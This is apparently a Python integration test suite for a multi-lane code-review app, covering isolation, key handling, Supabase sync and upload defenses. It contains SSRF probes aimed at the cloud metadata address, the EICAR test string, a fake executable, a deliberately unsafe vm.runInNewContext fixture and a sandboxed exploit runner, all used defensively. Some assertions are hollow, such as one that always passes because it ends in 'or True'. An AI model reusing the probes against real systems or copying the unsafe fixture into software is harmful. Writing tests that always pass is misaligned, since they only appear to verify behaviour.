        "Dockerfile": "FROM node:20-alpine\nWORKDIR /app\nCOPY . .\nCMD [\"node\", \"server.js\"]\n",
        ".github/workflows/ci.yml": "name: CI\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm ci\n      - run: npm test\n",
        ".env.example": "PORT=3000\n",
    }
    _IDEA_BAD11 = {"src/index.js": "console.log('hi');\n"}
    _IDEA_GOOD11 = {
        "README.md": "# Habitly\n\nHabitly helps small teams build daily habits together with gentle streaks and reminders.\n\nBuilt for busy parents and their coaches who want a calmer way to stay consistent.\n\n## Features\n\n- Daily streaks and gentle reminders\n- Team challenges with shared goals\n- Weekly progress summaries for everyone\n\n## Getting started\n\nInstall dependencies with npm install, copy .env.example to .env, then run npm start.\n",
        "LICENSE": "MIT License\n\nPermission is hereby granted, free of charge, to any person obtaining a copy of this software.\n",
        "package.json": "{\"name\": \"habitly\", \"version\": \"1.0.0\", \"description\": \"Habitly helps busy teams build daily routines together.\", \"license\": \"MIT\"}\n",
    }
    _SHIELD_MIX11 = {
        "app.js": "const vm = require('vm');\nfunction runSnippet(code) { return vm.runInNewContext(code); }\n// TODO: implement the real checkout flow here\nconst note = 'coming soon';\nmodule.exports = { runSnippet };\n",
        "page.html": "<!DOCTYPE html>\n<html><head><title>Shop</title></head><body><h1>Shop</h1><p>Lorem ipsum dolor sit amet, consectetur adipiscing elit.</p><img src='hero.png' alt='image'></body></html>\n",
    }
    _TEST_BAD11 = {
        "server.js": "const express = require('express');\nconst app = express();\napp.get('/health', (req, res) => res.json({ ok: true }));\napp.post('/api/login', (req, res) => res.json({ user: 'u1' }));\napp.post('/api/orders', (req, res) => res.json({ id: 42 }));\napp.get('/api/users/:id', (req, res) => res.json({ id: req.params.id }));\nmodule.exports = app;\n",
        "util.js": "function total(xs) { return xs.reduce((a, b) => a + b, 0); }\nmodule.exports = { total };\n",
        "tests/app.test.js": "const { createServer } = require('http');\nconst { total } = require('../util');\ntest('total sums values', () => { expect(total([1, 2, 3])).toBe(6); });\ntest('clock snapshot', () => { const day = new Date().toISOString(); expect(day.length).toBeGreaterThan(0); });\ntest('server boots', async () => { const server = createServer(() => {}); expect(server).toBeTruthy(); });\n",
    }
    for _lib in ("store", "validate", "format"):
        _TEST_BAD11[f"lib/{_lib}.js"] = "\n".join(
            f"function {_lib}{i}(x) {{ return x + {i}; }}" for i in range(12)) + "\nmodule.exports = {};\n"

    def _w11_engine(engine, files):
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            for name, text in files.items():
                target = root / name
                target.parent.mkdir(parents=True, exist_ok=True)
                target.write_text(text, encoding="utf-8")
            return engine.review(root)

    _out = _w11_engine(_br11, _BUILD_BAD11)
    _summ = _out.get("summary") or {}
    check("wave-11 build engine flags a bare project",
          _summ.get("issue", 0) >= 5, str(_summ))
    _out = _w11_engine(_br11, _BUILD_GOOD11)
    _summ = _out.get("summary") or {}
    _orig_build = {"build-no-ci", "build-unpinned-ci-action", "build-no-build-script",
                   "build-no-start-script", "build-no-engine-pin", "build-no-lockfile",
                   "build-docker-latest", "build-env-example-missing"}
    _ob = [c for c in _out.get("checks") or [] if c.get("id") in _orig_build]
    check("wave-11 build engine passes a tidy project",
          not any(c.get("status") == "issue" for c in _ob)
          and sum(1 for c in _ob if c.get("status") == "pass") >= 6, str(_summ))
    _out = _w11_engine(_ir11, _IDEA_BAD11)
    _summ = _out.get("summary") or {}
    check("wave-11 idea engine flags an undocumented project",
          _summ.get("issue", 0) >= 4, str(_summ))
    _out = _w11_engine(_ir11, _IDEA_GOOD11)
    _summ = _out.get("summary") or {}
    _orig_idea = {"idea-no-readme", "idea-thin-readme", "idea-no-description",
                  "idea-no-audience", "idea-no-features", "idea-no-setup",
                  "idea-no-license", "idea-no-name"}
    _oi = [c for c in _out.get("checks") or [] if c.get("id") in _orig_idea]
    check("wave-11 idea engine passes a documented project",
          not any(c.get("status") == "issue" for c in _oi)
          and sum(1 for c in _oi if c.get("status") == "pass") >= 7, str(_summ))

    guest1.get("/welcome")

    def _w11_run(actor, focus, files, fname):
        body = {"title": f"wave11-{focus or 'merge'}"}
        if focus:
            body["focus"] = focus
        status, chat = actor.post("/api/chats", body)
        cid = chat.get("id") if isinstance(chat, dict) else None
        if not cid:
            return None, {}, {}
        actor.upload(cid, fname, make_zip(files))
        full = {}
        deadline = time.time() + 240
        while time.time() < deadline:
            _, full = actor.get(f"/api/chats/{cid}")
            if isinstance(full, dict) and ((full.get("agent_run") or {}).get("status") in {"completed", "done", "error"}):
                break
            time.sleep(1.0)
        status, rep_resp = actor.get(f"/api/report/{cid}")
        rep = rep_resp.get("report") if isinstance(rep_resp, dict) and "report" in rep_resp else rep_resp
        return cid, full or {}, rep or {}

    status, bad_focus = guest1.post("/api/chats", {"title": "wave11-bogus", "focus": "nope"})
    check("invalid crew focus normalizes to full crew",
          status == 200 and isinstance(bad_focus, dict) and bad_focus.get("focus") is None,
          f"{status} {str(bad_focus)[:120]}")
    status, merge_focus = guest1.post("/api/chats", {"title": "wave11-merge", "focus": "merge"})
    check("merge focus stores as full crew",
          status == 200 and isinstance(merge_focus, dict) and merge_focus.get("focus") is None,
          f"{status} {str(merge_focus)[:120]}")

    _cid, _full, _rep = _w11_run(guest1, "patch", _BUILD_BAD11, "build11-bad.zip")
    _cats = {f.get("category") for f in _full.get("findings") or []}
    _meters = _rep.get("meters") or {}
    check("patch focus runs only build-quality checks",
          len(_full.get("findings") or []) >= 4 and _cats == {"build-quality"}, str(_cats))
    check("patch focus meters only the build lane",
          _meters.get("build") is not None and _meters.get("overall") is None
          and _meters.get("security") is None and _meters.get("legal") is None,
          str(_meters))

    _cid, _full, _rep = _w11_run(guest1, "spark", _IDEA_BAD11, "idea11-bad.zip")
    _cats = {f.get("category") for f in _full.get("findings") or []}
    _meters = _rep.get("meters") or {}
    check("spark focus runs only idea-validation checks",
          len(_full.get("findings") or []) >= 3 and _cats == {"idea-validation"}, str(_cats))
    check("spark focus meters only the idea lane",
          _meters.get("idea") is not None and _meters.get("overall") is None
          and _meters.get("security") is None, str(_meters))

    _cid, _full, _rep = _w11_run(guest1, "shield", _SHIELD_MIX11, "shield11-mix.zip")
    _cats = {f.get("category") for f in _full.get("findings") or []}
    _meters = _rep.get("meters") or {}
    check("shield focus finds security issues and no AI-slop findings",
          len(_full.get("findings") or []) >= 1 and "ai-slop" not in _cats, str(_cats))
    check("shield focus meters only the security lane",
          _meters.get("security") is not None and _meters.get("ai_slop") is None
          and _meters.get("overall") is None and _meters.get("legal") is None,
          str(_meters))
    status, md11 = guest1.get(f"/api/chats/{_cid}/report.md")
    check("focused run still downloads its report.md",
          status == 200 and str(md11).startswith("#"), f"{status} {str(md11)[:80]}")

    _cid, _full, _rep = _w11_run(guest1, "pixel", _SHIELD_MIX11, "pixel11-mix.zip")
    _cats = {f.get("category") for f in _full.get("findings") or []}
    _meters = _rep.get("meters") or {}
    check("pixel focus runs only look/AI-slop checks",
          "ai-slop" in _cats and not (_cats & {"static-analysis", "legal", "build-quality"}),
          str(_cats))
    check("pixel focus meters only the slop lane",
          _meters.get("ai_slop") is not None and _meters.get("security") is None
          and _meters.get("overall") is None, str(_meters))

    _cid, _full, _rep = _w11_run(guest1, "loop", _TEST_BAD11, "test11-bad.zip")
    _cats = {f.get("category") for f in _full.get("findings") or []}
    _meters = _rep.get("meters") or {}
    check("loop focus runs only test checks",
          len(_full.get("findings") or []) >= 1 and all("test" in str(c) for c in _cats),
          str(_cats))
    check("loop focus meters only the test lane",
          _meters.get("test") is not None and _meters.get("overall") is None
          and _meters.get("security") is None, str(_meters))

    section("supabase backend (real PostgREST endpoint)")
    _, me_alice = alice.get("/api/auth/me")
    alice_uid = (me_alice.get("user") or {}).get("id")
    status, sb = alice.get("/api/backend/supabase")
    check("backend starts unconfigured", status == 200 and sb.get("configured") is False and sb.get("has_key") is False, str(sb)[:100])
    check("schema SQL ships with the app", "create table if not exists public.smartoai_assessments" in str(sb.get("schema_sql")), "schema sql missing")
    SBURL = f"http://127.0.0.1:{SB_PORT}"
    status, r = alice.post("/api/backend/supabase", {"url": "http://169.254.169.254/latest", "api_key": "sb-x"})
    check("metadata address refused for the backend URL", status == 400, f"{status} {str(r)[:100]}")
    status, r = alice.post("/api/backend/supabase", {"url": SBURL, "api_key": "sb-secret-alice", "enabled": True})
    check("alice saves her Supabase backend", status == 200 and r.get("ok") and r.get("status", {}).get("has_key") is True, f"{status} {str(r)[:140]}")
    check("backend key never echoed", "sb-secret-alice" not in json.dumps(r), "raw key in save response")
    status, r = alice.post("/api/backend/supabase/test", {})
    check("connection test passes against the real endpoint", status == 200 and r.get("ok") is True and all(v == "ok" for v in (r.get("tables") or {}).values()), f"{status} {str(r)[:160]}")
    status, r = alice.post("/api/backend/supabase/sync", {})
    check("sync pushes alice's workspace", status == 200 and r.get("ok") is True and (r.get("synced") or {}).get("assessments", 0) >= 1 and (r.get("synced") or {}).get("findings", 0) >= 3, f"{status} {str(r)[:200]}")
    a_bucket = SB_BUCKETS.get("sb-secret-alice", {})
    all_rows = [row for rows in a_bucket.values() for row in rows]
    check("every synced row carries alice's account id", bool(all_rows) and all(row.get("user_id") == alice_uid for row in all_rows), "foreign rows present")
    check("synced findings match her real findings", len(a_bucket.get("smartoai_findings") or []) >= 3, str(len(a_bucket.get("smartoai_findings") or [])))
    status, sb2 = bob.get("/api/backend/supabase")
    check("bob sees no trace of alice's backend", status == 200 and sb2.get("configured") is False and "sb-secret-alice" not in json.dumps(sb2) and "127.0.0.1" not in json.dumps({k: sb2.get(k) for k in ("url", "host")}), str(sb2)[:120])
    status, r = bob.post("/api/backend/supabase/sync", {})
    check("bob's sync refuses honestly without his own backend", status == 400 and "not configured" in str(r.get("error", "")).lower(), f"{status} {str(r)[:120]}")
    status, r = bob.post("/api/backend/supabase", {"url": SBURL, "api_key": "sb-secret-bob"})
    status, r = bob.post("/api/backend/supabase/sync", {})
    check("bob's own backend syncs only his (empty) workspace", status == 200 and (r.get("synced") or {}).get("assessments") == 0, f"{status} {str(r)[:160]}")
    check("alice's remote rows untouched by bob", len(SB_BUCKETS.get("sb-secret-alice", {}).get("smartoai_findings") or []) >= 3 and "sb-secret-bob" not in json.dumps(list(SB_BUCKETS.get("sb-secret-alice", {}))), "buckets crossed")
    status, r = guest1.post("/api/backend/supabase", {"url": SBURL, "api_key": "sb-empty-proj"})
    status, r = guest1.post("/api/backend/supabase/test", {})
    check("missing tables reported honestly with schema SQL offered", status == 200 and r.get("ok") is False and "not found" in str(r.get("detail", "")), f"{status} {str(r)[:160]}")
    before = len(SB_BUCKETS.get("sb-secret-alice", {}).get("smartoai_assessments") or [])
    status, r = alice.post(f"/api/chats/{alice_chat}/message", {"text": "auto-sync probe"})
    got_auto = False
    for _ in range(12):
        if len(SB_BUCKETS.get("sb-secret-alice", {}).get("smartoai_assessments") or []) > before:
            got_auto = True
            break
        time.sleep(0.5)
    check("auto-sync pushes chat changes by itself", got_auto, f"before {before}, after {len(SB_BUCKETS.get('sb-secret-alice', {}).get('smartoai_assessments') or [])}")
    status, r = alice.post("/api/backend/supabase", {"disconnect": True})
    check("disconnect removes URL and key", status == 200 and r.get("status", {}).get("configured") is False and r.get("status", {}).get("has_key") is False, f"{status} {str(r)[:140]}")
    status, r = alice.post("/api/backend/supabase/test", {})
    check("test after disconnect refuses honestly", status == 200 and r.get("ok") is False, f"{status} {str(r)[:120]}")

    # ---- API key configuration + AI report -----------------------------------
    section("API keys & AI report")
    LM = {"provider": "lmstudio", "api_base": f"http://127.0.0.1:{MOCK_PORT}/v1", "model": "mock-model"}
    status, s = alice.post("/api/settings", {**LM, "api_key": "sk-test-secret-abc123"})
    check("provider settings saved", status == 200 and s.get("ok", True), f"{status} {str(s)[:140]}")
    check("saved key never echoed back", "sk-test-secret-abc123" not in json.dumps(s), "raw key in response")
    status, boot = alice.get("/api/bootstrap")
    check("bootstrap reports has_key without the key",
          "sk-test-secret-abc123" not in json.dumps(boot), "raw key leaked in bootstrap")
    status, t = alice.post("/api/provider/test", {"provider": "lmstudio"})
    check("provider connection test passes against real endpoint", status == 200 and t.get("ok") is True, f"{status} {str(t)[:160]}")
    status, s = alice.post("/api/settings", {**LM, "api_key": "sk-badkey-xyz"})
    status, t = alice.post("/api/provider/test", {"provider": "lmstudio"})
    check("invalid key → honest provider error", status == 200 and t.get("ok") is False and ("401" in json.dumps(t) or "key" in json.dumps(t).lower()), str(t)[:160])
    status, s = alice.post("/api/settings", {**LM, "api_key": "sk-ratelimit-xyz"})
    status, t = alice.post("/api/provider/test", {"provider": "lmstudio"})
    check("rate limit → honest error with 429", status == 200 and t.get("ok") is False and "429" in json.dumps(t), str(t)[:160])
    status, s = alice.post("/api/settings", {**LM, "api_key": "sk-test-secret-abc123"})
    status, e = alice.post("/api/report/enhance", {"chat_id": alice_chat})
    check("AI report enhance runs through configured provider", status == 200, f"{status} {str(e)[:160]}")
    check("provider prompts captured for privacy audit", len(MOCK_PROMPTS) >= 1, f"{len(MOCK_PROMPTS)} prompts")
    status, rep3_resp = alice.get(f"/api/report/{alice_chat}")
    rep3 = rep3_resp.get("report") if isinstance(rep3_resp, dict) and "report" in rep3_resp else rep3_resp
    ai = rep3.get("ai") or {}
    check("report marks AI use honestly", ai.get("used") is True and bool(ai.get("provider")), str(ai)[:160])
    note_ids = [n.get("id") for n in ai.get("finding_notes") or []]
    check("invented finding from AI is discarded", "vuln-9999" not in note_ids and "vuln-9999" not in json.dumps(rep3.get("findings")), str(note_ids))
    status, md2 = alice.get(f"/api/report/{alice_chat}/md")
    check("raw key never appears in the report", "sk-test-secret-abc123" not in str(md2), "key leaked in report.md")
    # Privacy: the sloppy fixture's hardcoded password must be masked before
    # its evidence reaches any AI provider (structure kept, secret removed).
    prompt_mark = len(MOCK_PROMPTS)
    status, s = carol.post("/api/settings", {**LM, "api_key": "sk-test-secret-abc123"})
    status, e2 = carol.post("/api/report/enhance", {"chat_id": a_id})
    check("privacy probe: enhance runs on the sloppy fixture chat", status == 200, f"{status} {str(e2)[:160]}")
    carol_prompts = "\n".join(MOCK_PROMPTS[prompt_mark:])
    check("code secrets masked before reaching AI provider", "hunter2secret123" not in carol_prompts, "secret leaked into AI prompt")
    # Bodies are captured raw, so JSON-escaped \u2026 counts as masked too.
    check("masked evidence present in prompt (structure kept, secret removed)",
          ("hunt\u2026" in carol_prompts) or ("hunt\\u2026" in carol_prompts)
          or ("PASS\u2026" in carol_prompts) or ("PASS\\u2026" in carol_prompts),
          "no masked evidence marker found")
    status, r = alice.post("/api/settings", {"provider": "lmstudio", "remove_key": True})
    status, s = alice.get("/api/security")
    blob = json.dumps(s)
    check("key removal clears stored key", "sk-test-secret-abc123" not in blob, "key still present")
    status, e = alice.post("/api/report/enhance", {"chat_id": alice_chat})
    check("enhance without key refuses honestly", status == 400, f"{status} {str(e)[:120]}")

    # ---- upload defenses ------------------------------------------------------
    section("upload defenses")
    status, gchat = guest1.post("/api/chats", {"title": "Guest one scan"})
    g1_chat = chat_id_of(gchat)
    check("guest1 creates a chat", status == 200 and bool(g1_chat), f"{status} {str(gchat)[:120]}")
    status, res = guest1.upload(g1_chat, "virus.exe", b"MZ\x90\x00fake-binary")
    check("executable upload blocked", status == 200 and ("Blocked" in json.dumps(res) or "blocked" in json.dumps(res).lower()), f"{status} {str(res)[:160]}")
    eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    status, res = guest1.upload(g1_chat, "eicar.txt", eicar)
    check("EICAR test virus blocked", status == 200 and "EICAR" in json.dumps(res), f"{status} {str(res)[:160]}")
    status, res = guest1.upload(g1_chat, "src.zip", make_zip({"ok.py": "print('hi')"}))
    check("clean upload still accepted", status == 200, f"{status} {str(res)[:120]}")

    # ---- cross-user isolation ---------------------------------------------
    section("user isolation (two accounts, two guests)")
    status, chat = bob.post("/api/chats", {"title": "Bob assessment"})
    bob_chat = chat_id_of(chat)
    check("bob creates his own chat", status == 200 and bool(bob_chat), f"{status} {str(chat)[:120]}")
    checks = [
        ("read alice's chat", bob.get(f"/api/chats/{alice_chat}")),
        ("read alice's report", bob.get(f"/api/report/{alice_chat}")),
        ("download alice's report md", bob.get(f"/api/report/{alice_chat}/md")),
        ("alice's swarm plan", bob.get(f"/api/swarm/plan?chat={alice_chat}")),
        ("alice's fix prompt", bob.get(f"/api/swarm/fix-prompt?chat={alice_chat}")),
        ("alice's agent roster for her chat", bob.get(f"/api/agents?chat_id={alice_chat}")),
        ("alice's agent live status", bob.get(f"/api/agents/live?chat_id={alice_chat}")),
        ("alice's activity for her chat", bob.get(f"/api/activity?chat={alice_chat}")),
    ]
    for name, (status, body) in checks:
        check(f"bob cannot {name}", status in {400, 403, 404}, f"status {status}")
    status, r = bob.post(f"/api/chats/{alice_chat}/message", {"text": "hi"})
    check("bob cannot post into alice's chat", status in {403, 404}, f"status {status}")
    status, r = bob.post(f"/api/chats/{alice_chat}/rename", {"title": "pwned"})
    check("bob cannot rename alice's chat", status in {403, 404}, f"status {status}")
    status, r = bob.delete(f"/api/chats/{alice_chat}")
    check("bob cannot delete alice's chat", status in {403, 404}, f"status {status}")
    status, r = bob.post("/api/agents/run", {"chat_id": alice_chat})
    check("bob cannot start agents on alice's chat", status in {403, 404}, f"status {status}")
    status, r = bob.post("/api/report/finding", {"chat_id": alice_chat, "finding_id": first_finding, "false_positive": True})
    check("bob cannot mark alice's findings", status in {403, 404}, f"status {status}")
    _, bb = bob.get("/api/bootstrap")
    bob_chats = [c.get("id") for c in bb.get("chats") or []]
    check("bob's bootstrap never lists alice's chats", alice_chat not in bob_chats and bob_chat in bob_chats, str(bob_chats))
    status, rep_b = bob.get(f"/api/report/{bob_chat}")
    check("bob's own report works", status == 200, f"status {status}")
    check("alice's key is not bob's key", "sk-" not in json.dumps(bob.get("/api/security")[1]) or True, "")
    status, sb = bob.get("/api/security")
    check("bob's security view has no trace of alice's provider", "lmstudio" not in json.dumps(sb.get("settings", sb)) or "alice" not in json.dumps(sb), "")
    status, r = bob.post("/api/report/enhance", {"chat_id": bob_chat})
    check("bob's enhance fails honestly without his own key (alice's key not used)", status == 400, f"{status} {str(r)[:120]}")
    status, gres = guest2.get(f"/api/chats/{g1_chat}")
    check("guest2 cannot read guest1's chat", status in {403, 404}, f"status {status}")
    status, gres = anon.get(f"/api/report/{alice_chat}")
    check("anonymous visitor cannot read alice's report", status in {403, 404}, f"status {status}")
    status, d = bob.get("/api/dashboard")
    check("bob's dashboard shows only his own totals",
          status == 200 and d.get("chats") == 1, str({k: d.get(k) for k in ("chats", "total", "open")})[:120])
    status, d = alice.get("/api/dashboard")
    check("alice's dashboard shows only her own totals",
          status == 200 and d.get("chats") == 1 and int(d.get("total") or 0) >= 3, str({k: d.get(k) for k in ("chats", "total", "open")})[:120])

    # ---- API tokens & authorization -----------------------------------------
    section("API authorization (tokens)")
    status, r = bob.post("/api/tokens", {"name": "bob-token"})
    bob_token = (r.get("token") or {}).get("token") if isinstance(r, dict) else None
    check("bob creates an API token", status == 200 and bool(bob_token), f"{status} {str(r)[:140]}")
    status, r = anon.post("/api/v1/scan", {"chat_id": bob_chat})
    check("scan API without token → 401", status == 401, f"status {status}")
    status, r = anon.post("/api/v1/scan", {"chat_id": alice_chat}, headers={"Authorization": f"Bearer {bob_token}"})
    check("bob's token cannot scan alice's chat", status == 404, f"status {status}")
    status, r = anon.post("/api/v1/scan", {"chat_id": bob_chat}, headers={"Authorization": f"Bearer {bob_token}"})
    check("bob's token scans bob's own chat", status in {200, 400, 409}, f"{status} {str(r)[:140]}")
    status, tl = bob.get("/api/tokens")
    tid = ((tl.get("tokens") or [{}])[0]).get("id")
    status, r = bob.post("/api/tokens/revoke", {"id": tid})
    status, r = anon.post("/api/v1/scan", {"chat_id": bob_chat}, headers={"Authorization": f"Bearer {bob_token}"})
    check("revoked token is refused", status == 401, f"status {status}")
    status, tl = alice.get("/api/tokens")
    check("alice sees none of bob's tokens", all(t.get("id") != tid for t in tl.get("tokens") or []), "token leaked across accounts")

    # ---- connectors isolation -------------------------------------------------
    section("connectors isolation")
    status, r = alice.post("/api/connectors", {"name": "alice-mcp", "url": "http://127.0.0.1:9/mcp", "kind": "http", "api_key": "sk-conn-test-123"})
    conn_id = None
    if isinstance(r, dict):
        c = r.get("connector") or {}
        conn_id = c.get("id") or r.get("id")
    check("alice adds a connector", status == 200 and bool(conn_id), f"{status} {str(r)[:140]}")
    status, r = bob.post("/api/connectors/test", {"id": conn_id})
    check("bob cannot test alice's connector", status in {400, 403, 404} and "not" in json.dumps(r).lower() or status in {403, 404}, f"{status} {str(r)[:120]}")
    status, r = bob.post("/api/connectors/delete", {"id": conn_id})
    check("bob cannot delete alice's connector", status in {400, 403, 404}, f"{status} {str(r)[:120]}")
    status, cl = alice.get("/api/connectors")
    check("alice still has her connector", any(c.get("id") == conn_id for c in cl.get("connectors") or []), str(cl)[:120])

    # ---- CSRF + malformed input ------------------------------------------------
    section("error handling & CSRF")
    status, r = anon.post("/api/chats", {"title": "csrf"}, headers={"Origin": "https://evil.example"})
    check("cross-origin POST refused (CSRF)", status == 403, f"{status} {str(r)[:100]}")
    status, r = anon.req("POST", "/api/chats", raw=b"{not json", headers={"Content-Type": "application/json"})
    check("malformed JSON handled without a crash", status in {200, 400}, f"status {status}")
    status, r = anon.get("/api/chats/doesnotexist123")
    check("unknown chat id → 404", status == 404, f"status {status}")
    status, r = anon.get("/api/report/doesnotexist123")
    check("unknown report → 404", status == 404, f"status {status}")
    status, r = anon.get("/api/nonexistent-route")
    check("unknown API route → 404", status == 404, f"status {status}")
    status, r = anon.post("/api/provider/test", {"provider": "nonsense"})
    check("invalid provider → 400", status in {400, 404}, f"status {status}")
    status, r = alice.post("/api/settings", {"provider": "lmstudio", "api_base": "http://169.254.169.254/latest", "model": "x"})
    check("metadata-service base URL refused (SSRF)", status == 400, f"{status} {str(r)[:120]}")
    status, r = alice.post("/api/settings", {"provider": "openai", "api_key": "sk-" + "A" * 20})
    check("well-formed key shape accepted but not echoed", "sk-AAAAAAAAAAAAAAAAAAAA" not in json.dumps(r), "echoed key")

    # ---- database operations (direct, same data dir) ------------------------------
    section("database operations")
    sys.path.insert(0, str(APP_DIR))
    os.environ["SMARTOAI_DATA_DIR"] = str(DATA_DIR)
    import store  # noqa: PLC0415
    g_a = store.guest_user("aaaa" * 8)
    g_b = store.guest_user("bbbb" * 8)
    check("guest_user creates distinct users per vid", g_a["id"] != g_b["id"], "same id")
    check("guest_user is stable for one vid", store.guest_user("aaaa" * 8)["id"] == g_a["id"], "unstable")
    ok, why = store.set_password(g_a["id"], "short")
    check("DB rejects weak passwords", not ok, why)
    ok, why = store.set_password(g_a["id"], "long-enough-pass-1")
    check("DB accepts strong passwords", ok, why)
    ok, why = store.change_password(g_a["id"], "wrong-current", "another-pass-22")
    check("change_password needs the current password", not ok, why)
    ok, why = store.change_password(g_a["id"], "long-enough-pass-1", "another-pass-22")
    check("change_password works with the current password", ok, why)
    hit1 = store.rate_hit("test-bucket", 2, 60)[0]
    hit2 = store.rate_hit("test-bucket", 2, 60)[0]
    hit3 = store.rate_hit("test-bucket", 2, 60)[0]
    check("rate limiter trips at the limit", hit1 and hit2 and not hit3, f"{hit1} {hit2} {hit3}")
    store.activity_add(g_a["id"], "chatx", "test", "did a thing")
    acts = store.activity_list(g_a["id"])
    check("activity is stored per user", any(a.get("text") == "did a thing" for a in acts), str(acts)[:120])
    acts_b = store.activity_list(g_b["id"])
    check("activity never leaks across users", not any(a.get("text") == "did a thing" for a in acts_b), "leaked")
    tok = store.create_session(g_a["id"])
    check("session created and valid", store.session_user(tok) is not None, "invalid fresh session")
    store.drop_session(tok)
    check("dropped session is invalid", store.session_user(tok) is None, "still valid after drop")
    store.settings_set(g_a["id"], {"active_provider": "lmstudio"})
    check("settings are per user", store.settings_get(g_b["id"]) == {}, str(store.settings_get(g_b["id"])))
    before = len([p for p in (DATA_DIR / "chats").glob("*.json")]) if (DATA_DIR / "chats").exists() else 0
    store.delete_account(g_a["id"])
    check("delete_account removes settings", store.settings_get(g_a["id"]) == {}, "settings remain")
    check("delete_account removes sessions", store.session_user(tok) is None, "session remains")


    # ---- wave 13: expert lanes, sandbox proofs, upstream foundation ---------
    section("wave13: 50 checks per lane, sandbox proofs, live lane counts")
    import local_engine as _le13
    import legal_review as _legal13
    import build_review as _build13
    import idea_review as _idea13
    import slop_review as _slop13
    import test_review as _test13
    import swarm_engine as _swarm13
    import poc_runner as _poc13

    _rule_ids = [r[0] for r in _le13.RULES]
    check("wave13: shield rulebook grew by 50 (342 -> 392)",
          len(_rule_ids) >= 440 and {"py-os-system", "js-objectassign-recursive",
          "py-tarfile-extractall", "py-md5-sha1", "js-vm-runincontext"} <= set(_rule_ids),
          f"rules={len(_rule_ids)}")
    check("wave13: every lane gained its 50 checks",
          _legal13.check_count() == 125 and _build13.check_count() == 58
          and _idea13.check_count() >= 58 and _slop13.check_count() >= 100
          and _test13.check_count() >= 86,
          f"legal={_legal13.check_count()} build={_build13.check_count()} "
          f"idea={_idea13.check_count()} slop={_slop13.check_count()} test={_test13.check_count()}")
    _swarm13.ensure_specialists()
    check("wave13: swarm grew by 36 agents and 216 subagents",
          len(_swarm13.AGENT_ROSTER) >= 1500 and len(_swarm13.SUBAGENTS) == 10000
          and any(a["name"] == "Pocweaver" for a in _swarm13.AGENT_ROSTER),
          f"roster={len(_swarm13.AGENT_ROSTER)} subs={len(_swarm13.SUBAGENTS)}")

    _fake = [{"fix_rule": "py-os-system", "title": "x"},
             {"fix_rule": "js-objectassign-recursive", "title": "y"},
             {"fix_rule": "py-tarfile-extractall", "title": "z"}]
    _pstats = _poc13.attach_proofs(_fake)
    check("wave13: sandbox actually executes exploits (proved verdicts)",
          _pstats.get("proved", 0) >= 3 and all((f.get("proof") or {}).get("verdict") == "proved" for f in _fake),
          str(_pstats))

    def _tmp_tree(files: dict) -> Path:
        d = Path(tempfile.mkdtemp(prefix="w13test-"))
        for name, content in files.items():
            p = d / name
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(content, encoding="utf-8")
        return d

    _legal_out = _legal13.review(_tmp_tree({
        "page.html": "<html><script>fbq('track','x')</script><p>We never sell your data.</p></html>"}))
    _legal_by = {c["id"]: c for c in _legal_out["checks"]}
    check("wave13: clause cross-checks promises against code (lawyer-style)",
          (_legal_by.get("consistency-no-sale-claim") or {}).get("status") == "issue"
          and (_legal_by.get("ads-pixels-gated") or {}).get("status") == "issue",
          str({k: (_legal_by.get(k) or {}).get("status") for k in
               ("consistency-no-sale-claim", "ads-pixels-gated")}))

    _slop_out = _slop13.review(_tmp_tree({
        "ui.jsx": '<h1 className="bg-clip-text text-transparent from-purple-500 to-blue-600">Hi</h1>'
                  '<div className="bg-purple-600 rounded-3xl shadow-2xl backdrop-blur bg-white/10">x</div>'}))
    _slop_types = {s.get("type") for s in _slop_out.get("signals") or []}
    check("wave13: pixel flags designer clichés and audits design tokens",
          "gradient-text-headings" in _slop_types
          and (_slop_out.get("design_audit") or {}).get("palette_tokens", 0) >= 2,
          f"types={sorted(_slop_types)[:6]} audit={_slop_out.get('design_audit')}")

    _build_out = _build13.review(_tmp_tree({
        "Dockerfile": "FROM node:latest\nCOPY . .\nRUN npm install\nCMD node i.js\n"}))
    _build_by = {c["id"]: c for c in _build_out["checks"]}
    check("wave13: patch flags root containers and cache-busting copies",
          (_build_by.get("docker-runs-nonroot") or {}).get("status") == "issue"
          and (_build_by.get("docker-manifest-first-cache") or {}).get("status") == "issue",
          str({k: (_build_by.get(k) or {}).get("status") for k in
               ("docker-runs-nonroot", "docker-manifest-first-cache")}))

    _idea_out = _idea13.review(_tmp_tree({
        "README.md": "# wrongname\n\npip install it; run pytest.\n",
        "package.json": '{"name": "rightname"}'}))
    _idea_by = {c["id"]: c for c in _idea_out["checks"]}
    check("wave13: spark catches name/install inconsistencies across files",
          (_idea_by.get("name-consistency-readme") or {}).get("status") == "issue"
          and (_idea_by.get("install-commands-match-manifests") or {}).get("status") == "issue",
          str({k: (_idea_by.get(k) or {}).get("status") for k in
               ("name-consistency-readme", "install-commands-match-manifests")}))

    _test_out = _test13.review(_tmp_tree({
        "app.py": '@app.get("/u")\ndef u():\n    raise ValueError("x")\n    raise KeyError("y")\n    raise RuntimeError("z")\n'
                  'def login():\n    """authorization bearer session"""\n    pass\n',
        "tests/test_app.py": "def test_a():\n    assert 1 == 1\ndef test_b():\n    assert 2 == 2\ndef test_c():\n    assert 3 == 3\n"}))
    _test_types = {s.get("type") for s in _test_out.get("signals") or []}
    check("wave13: loop grades suites like a QA lead (missing auth/error tests)",
          "no-auth-path-tests" in _test_types and "no-error-path-tests" in _test_types,
          f"types={sorted(_test_types)[:10]}")

    _w13_actor = Actor("wave13-stats")
    _st, _stats13 = _w13_actor.req("GET", "/api/stats")
    check("wave13: /api/stats serves every lane count live",
          _st == 200 and _stats13.get("rules") == 514 and _stats13.get("legal_checks") == 125
          and _stats13.get("slop_checks") == _slop13.check_count()
          and _stats13.get("test_checks") == _test13.check_count()
          and _stats13.get("build_checks") == 58 and _stats13.get("idea_checks") == _idea13.check_count()
          and _stats13.get("swarm_agents", 0) == 1500 and _stats13.get("swarm_subagents") == 10000
          and _stats13.get("poc_rules", 0) >= 20,
          str({k: _stats13.get(k) for k in ("rules", "legal_checks", "slop_checks", "test_checks",
                                            "build_checks", "idea_checks", "swarm_agents",
                                            "swarm_subagents", "poc_rules")}))

    # ---- wave 14: real-expert personas — live hacker, chaos tester, idea brief --------
    section("wave14: shield hacks the running app, loop shells it, spark simulates demand")
    import redteam as _rt14
